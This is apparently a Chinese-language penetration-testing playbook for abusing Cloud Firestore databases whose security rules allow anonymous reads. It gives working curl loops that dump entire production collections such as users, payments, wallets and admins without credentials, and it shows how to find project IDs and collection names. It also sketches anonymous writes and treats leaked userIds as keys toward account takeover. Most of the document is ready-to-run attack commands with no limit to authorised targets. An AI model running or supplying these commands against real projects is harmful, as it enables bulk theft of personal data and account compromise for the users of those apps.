# Cloud Firestore 安全规则 allow read 全开 → 未认证匿名读生产集合

适用面：Firebase / GCP Cloud Firestore。安全规则里对某集合（或 `match /{document=**}`）写了
`allow read: if true;`（老项目常见的 public/测试模式遗留），则 Firestore REST API v1 可被完全匿名读取。
**不需要 API key、不需要 OAuth token、不需要 Firebase idToken。**
影响：全量文档（PII、内部 firebase userId、createdAt、业务状态字段）外泄；userId 可作为后续账号
关联/接管的键（配合 identitytoolkit 的 accounts:lookup 等，需目标 apiKey）。

---

## 0. 前置：拿 project ID（唯一的门槛）

project ID ≠ project number，不能乱猜。常见来源：
- 前端 bundle / `firebase-config.json` / `__/firebase/init.json` / `VITE_FIREBASE_*` 里的 `projectId`
- `<project>.appspot.com` 的 GCS 桶回显（403/404 的报错里就带 project id）
- `<project>.firebaseapp.com`、`<project>.web.app` 存在性
- 后端报错页、CI 配置、前端注释

---

## 1. 一发定性：匿名读一个常见集合

```bash
curl -s -D - \
  'https://firestore.googleapis.com/v1/projects/<PROJECT_ID>/databases/(default)/documents/users?pageSize=300' \
  -o users.json
head -c 400 users.json
```

判据（全部满足即成立）：
- `HTTP/2 200`
- `content-type: application/json`
- body 含 `"documents":[{"name":"projects/<PROJECT_ID>/databases/(default)/documents/users/<docId>","fields":{...}}`
- 请求未带 `Authorization`、未带 `?key=`

---

## 2. 翻页取全量

```bash
P=<PROJECT_ID>; TOKEN=""
for i in $(seq 1 50); do
  curl -s "https://firestore.googleapis.com/v1/projects/$P/databases/(default)/documents/users?pageSize=300${TOKEN:+&pageToken=$TOKEN}" -o p$i.json
  TOKEN=$(python3 -c "import json,sys;print(json.load(open('p$i.json')).get('nextPageToken',''))" 2>/dev/null)
  [ -z "$TOKEN" ] && break
  sleep 1
done
```
注意：`nextPageToken` 为空即到底；200 但 `{}` 表示该集合为空或不存在。

---

## 3. 判定"是规则全开"而不是"接口默认行为"（必做，否则会误报）

三个阴性对照，缺一不可：

```bash
# A) 同族/兄弟项目，带该项目自己的 web apiKey —— 规则已收紧时会 403
curl -s 'https://firestore.googleapis.com/v1/projects/<OTHER_PROJECT>/databases/(default)/documents/users?key=<OTHER_WEB_API_KEY>'
# 期望（阴性）：403 {"error":{"code":403,"message":"Missing or insufficient permissions.","status":"PERMISSION_DENIED"}}

# B) 未启用 Firestore 的项目
curl -s 'https://firestore.googleapis.com/v1/projects/<UNUSED_PROJECT>/databases/(default)/documents/users'
# 期望（阴性）：403 "Cloud Firestore API has not been used in project <X> before or it is disabled"

# C) 规则层面的主动证据：读一个肯定不存在的集合
curl -s 'https://firestore.googleapis.com/v1/projects/<PROJECT_ID>/databases/(default)/documents/zz_no_such_collection_9911?pageSize=2'
# allow read 全开 → 200 {}（注意是 200 空，不是 404，也不是 403）
# 若这里返回 403，说明规则限制了读，前面的 200 只可能是别的路径/别的原因
```

结论写法：A/B 证明"目标 200 不是 Firestore 的默认行为"，C 证明"读规则是 allow read: if true"。

---

## 4. 枚举其它集合

集合名来源：
- 前端 bundle：`db.collection('xxx')`、`collection(db, "xxx")`、`doc(db, "xxx", ...)`
- 已知字段反推（`userId`/`walletId`/`orderId` 通常对应 users/wallets/orders）
- 业务常识：`users, orders, payments, deposits, withdrawals, wallets, transactions, config, settings, admins, sessions, kyc, bonus, promotions`

```bash
for c in users orders payments withdrawals wallets config admins sessions; do
  code=$(curl -s -o /tmp/c.json -w '%{http_code}' "https://firestore.googleapis.com/v1/projects/<PROJECT_ID>/databases/(default)/documents/$c?pageSize=2")
  echo "$c $code $(wc -c </tmp/c.json)"
  sleep 1
done
```
判据：`200` 且 body 含 `"documents"` = 该集合有数据且匿名可读；`200 {}` = 规则放行但集合空/不存在；
`403` = 该集合被单独限制（仍可试父子路径/子集合）。

`documents:runQuery` 结构化查询（字段过滤/sort/limit）：
```bash
curl -s -X POST 'https://firestore.googleapis.com/v1/projects/<PROJECT_ID>/databases/(default)/documents:runQuery' \
  -H 'Content-Type: application/json' \
  -d '{"structuredQuery":{"from":[{"collectionId":"users"}],"limit":5}}'
```

写面（**未在本目标验证**，仅列为待试项）：规则若同时 `allow write: if true`，可尝试
`POST .../documents/<col>?documentId=<newid>` 或 `PATCH .../documents/<col>/<id>` 创建/改文档。
先在测试项目验证，生产环境不要盲写。

---

## 5. 失败常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 403 `PERMISSION_DENIED` / `Missing or insufficient permissions` | 规则已收紧，匿名不可读 | 需先过 Firebase Auth 拿 idToken，带 `Authorization: Bearer <idToken>`；或找 App Check 门槛 |
| 403 `Cloud Firestore API has not been used in project ... before or it is disabled` | 该项目根本没启用 Firestore | 换项目，不是漏洞 |
| 403 `Requests from this ... are blocked` / 400 `API key not valid` | API key 受限/来源限制 | 去掉 key 再试；固定出口 |
| 404 / `Project ... does not exist` | project ID 写错（拿的是 project number 或名字） | 回到第 0 步重新取 projectId |
| 429 `RESOURCE_EXHAUSTED` | 匿名配额 | 降频 ≥1s/请求，放大 pageSize |
| 200 但 `{}` | 集合名错或空集合 | 换集合名；注意"不存在"在放行规则下也是 200 |
| 回显不稳定/超时 | 本机系统代理落到不同边缘 | `--noproxy '*'` 或固定一个出口后重测 |

---

## 6. 记录模板

- project_id：
- 入口：`https://firestore.googleapis.com/v1/projects/<p>/databases/(default)/documents/<collection>`
- 命中集合 / 文档数 / 关键字段：
- 阴性对照 A（兄弟项目 403）/ B（未启用 403）/ C（不存在集合 200 {}）：
- 已泄露字段与可关联键（如 firebase userId）：
